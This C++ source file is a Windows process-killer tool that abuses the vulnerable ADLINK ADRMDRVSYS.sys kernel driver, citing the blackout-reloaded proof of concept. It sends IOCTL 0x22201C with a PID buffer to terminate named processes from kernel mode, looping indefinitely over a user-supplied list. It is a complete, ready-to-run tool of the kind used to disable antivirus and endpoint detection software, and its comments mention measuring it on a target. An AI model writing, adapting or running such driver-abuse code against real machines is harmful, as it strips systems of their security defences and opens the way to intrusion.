#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdint>
#include <cstring>
#include <cstdio>

namespace {
    // ADRMDRVSYS.sys (ADLINK, "Warsaw_PM" service) process termination.
    // Verified against: https://github.com/tijme/blackout-reloaded
    // (BlackoutReloaded.c, TerminateProcessFromKernel): 1036-byte zeroed buffer,
    // target PID as uint64 in the first 8 bytes, the SAME buffer as output.
    constexpr DWORD IOCTL_KILL_PROCESS = 0x22201C;
    // Measured on-target (devprobe): the driver creates \\.\ADRMDRVSYS;
    // keep Warsaw_PM as fallback (PoC service name).
    constexpr const wchar_t* DRIVER_PATHS[] = { L"\\\\.\\ADRMDRVSYS", L"\\\\.\\Warsaw_PM" };
    constexpr DWORD SYSTEM_BUFFER_LENGTH = 1036;

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;


    // Drivers create the DOS device lazily; retry the open for up to ~10s.
    HANDLE hDevice = INVALID_HANDLE_VALUE;
    for (int attempt = 0; attempt < 20; ++attempt) {
        for (const wchar_t* path : DRIVER_PATHS) {
            hDevice = CreateFileW(path, GENERIC_READ | GENERIC_WRITE,
                                  FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                                  OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
            if (hDevice != INVALID_HANDLE_VALUE) break;
        }
        if (hDevice != INVALID_HANDLE_VALUE) break;
        if (attempt == 0)
            printf("[*] Waiting for device (last error %lu)...\n", GetLastError());
        Sleep(500);
    }
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver handle. Error: %lu\n", GetLastError());
        return;
    }
    printf("[+] Connected to driver. Monitoring for processes...\n");

    // 1036-byte zeroed in/out buffer, same as the blackout-reloaded PoC.
    std::vector<uint8_t> systemBuffer(SYSTEM_BUFFER_LENGTH, 0);
    DWORD bytesReturned;

    while (true) {
        bytesReturned = 0;
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            printf("[*] Sending IOCTL 0x22201C to terminate PID %lu...\n", pid);

            // PID as uint64 in the first 8 bytes; rest of the buffer stays zeroed.
            uint64_t pid64 = static_cast<uint64_t>(pid);
            memcpy(systemBuffer.data(), &pid64, sizeof(pid64));

            BOOL success = DeviceIoControl(hDevice, IOCTL_KILL_PROCESS,
                                           systemBuffer.data(), SYSTEM_BUFFER_LENGTH,
                                           systemBuffer.data(), SYSTEM_BUFFER_LENGTH,
                                           &bytesReturned, nullptr);

            if (!success) {
                printf("[-] DeviceIoControl failed for PID %lu. Error: %lu\n", pid, GetLastError());
            } else {
                printf("[+] Success! IOCTL sent for PID %lu.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
